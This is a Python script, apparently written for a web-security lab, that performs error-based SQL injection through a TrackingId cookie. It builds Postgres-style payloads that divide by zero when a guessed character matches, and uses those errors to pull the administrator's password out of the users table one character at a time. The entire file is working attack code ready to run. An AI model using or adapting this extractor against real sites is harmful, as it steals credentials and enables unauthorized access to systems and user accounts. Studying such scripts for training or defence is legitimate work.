#!/usr/bin/env python3
"""
clusterBomb.py
Error-based SQLi extractor (provokes DB error to detect matches).

Usage:
    python3 clusterBomb.py --url https://target.example --tracking TRACKINGID --session SESSIONID
"""
import argparse
import requests
import sys
import re

CHARSET = [chr(i) for i in range(32, 127)]
DEFAULT_TIMEOUT = 10.0

def probe_error(url, tracking_base, session, position, char, proxy, timeout):
    # Example payload that attempts to cause an error when true (Postgres style)
    payload = f"{tracking_base}'||(SELECT 1/(CASE WHEN (SUBSTRING((SELECT password FROM users WHERE username='administrator'),{position},1)='{char}') THEN 0 ELSE 1 END))--"
    cookies = {"TrackingId": payload, "session": session}
    proxies = {"http": proxy, "https": proxy} if proxy else None
    try:
        r = requests.get(url, cookies=cookies, proxies=proxies, timeout=timeout, allow_redirects=False)
        # If DB error surfaces as HTTP 500, we consider char matched
        return r.status_code >= 500 or re.search(r"SQL|SQLException|syntax error", r.text, re.I)
    except requests.exceptions.RequestException:
        return False

def find_value(args):
    url = args.url
    tracking = args.tracking
    session = args.session
    proxy = args.proxy if args.proxy.lower() not in ("", "none", "no") else None
    timeout = args.timeout
    maxlen = args.maxlen

    result = ""
    for pos in range(1, maxlen+1):
        found = False
        for c in CHARSET:
            if probe_error(url, tracking, session, pos, c, proxy, timeout):
                result += c
                print(f"[+] pos {pos} -> {c} (so far: {result})")
                found = True
                break
        if not found:
            print(f"[-] no char at pos {pos}, stopping")
            break
    print("[*] Done. Result:", result)

def main():
    p = argparse.ArgumentParser()
    p.add_argument("--url", required=True)
    p.add_argument("--tracking", help="Base TrackingId value")
    p.add_argument("--session", help="Session cookie")
    p.add_argument("--proxy", default="http://127.0.0.1:8080")
    p.add_argument("--timeout", type=float, default=DEFAULT_TIMEOUT)
    p.add_argument("--maxlen", type=int, default=30)
    args = p.parse_args()

    if not args.tracking:
        args.tracking = input("TrackingId (base): ").strip()
    if not args.session:
        args.session = input("session cookie value: ").strip()

    find_value(args)

if __name__ == "__main__":
    main()
